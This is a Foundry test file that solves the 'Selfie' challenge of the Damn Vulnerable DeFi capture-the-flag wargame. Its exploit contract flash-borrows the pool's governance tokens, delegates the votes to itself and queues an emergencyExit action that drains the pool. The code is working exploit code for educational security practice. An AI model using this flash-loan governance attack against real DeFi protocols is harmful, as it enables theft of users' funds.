// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "../../src/DamnValuableVotes.sol";
import {SimpleGovernance} from "../../src/selfie/SimpleGovernance.sol";
import {SelfiePool} from "../../src/selfie/SelfiePool.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";

contract SelfieChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Deploy token
        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);

        // Deploy governance contract
        governance = new SimpleGovernance(token);

        // Deploy pool
        pool = new SelfiePool(token, governance);

        // Fund the pool
        token.transfer(address(pool), TOKENS_IN_POOL);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public view {
        assertEq(address(pool.token()), address(token));
        assertEq(address(pool.governance()), address(governance));
        assertEq(token.balanceOf(address(pool)), TOKENS_IN_POOL);
        assertEq(pool.maxFlashLoan(address(token)), TOKENS_IN_POOL);
        assertEq(pool.flashFee(address(token), 0), 0);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_selfie() public checkSolvedByPlayer {
        //1. flashloan send tokens to play get enough votes and queue action to call emergencyExit to recovery address
        SelfiePoolExploit exploit = new SelfiePoolExploit(token, governance, pool, recovery);
        exploit.execute();

        //2. wait for 2 days
        vm.warp(block.timestamp + 2 days);
        //3. execute action
        exploit.executeAction();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player has taken all tokens from the pool
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery account");
    }
}




contract SelfiePoolExploit is IERC3156FlashBorrower {
    DamnValuableVotes voteToken;
    SimpleGovernance governance;
    SelfiePool pool;
    address Owner;
    uint256 public actionId;
    address recovery;

    constructor(DamnValuableVotes _token, SimpleGovernance _governance, SelfiePool _pool, address _recovery) {
        voteToken = _token;
        governance = _governance;
        pool = _pool;
        recovery = _recovery;
        Owner = msg.sender;
    }
    function execute() external  {
        require(msg.sender == Owner, "Not owner");
        pool.flashLoan(this, address(voteToken), voteToken.balanceOf(address(pool)), bytes(""));
    }
 

    function onFlashLoan(
        address initiator,
        address token,
        uint256 amount,
        uint256 fee,
        bytes calldata data
    ) external override returns (bytes32) {
        require(initiator == address(this), "Not initiator");
        require(token == address(voteToken), "Not token");
        // delegate votes to self
        voteToken.delegate(address(this));
        
        // make governance action to call emergencyExit to Owner
        bytes memory actionData = abi.encodeWithSignature("emergencyExit(address)", recovery);
        actionId = governance.queueAction(address(pool), 0, actionData);

        // give back loan
        DamnValuableVotes(token).approve(address(pool), amount+fee);
        
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function executeAction( )external {

        governance.executeAction(actionId);
    }
}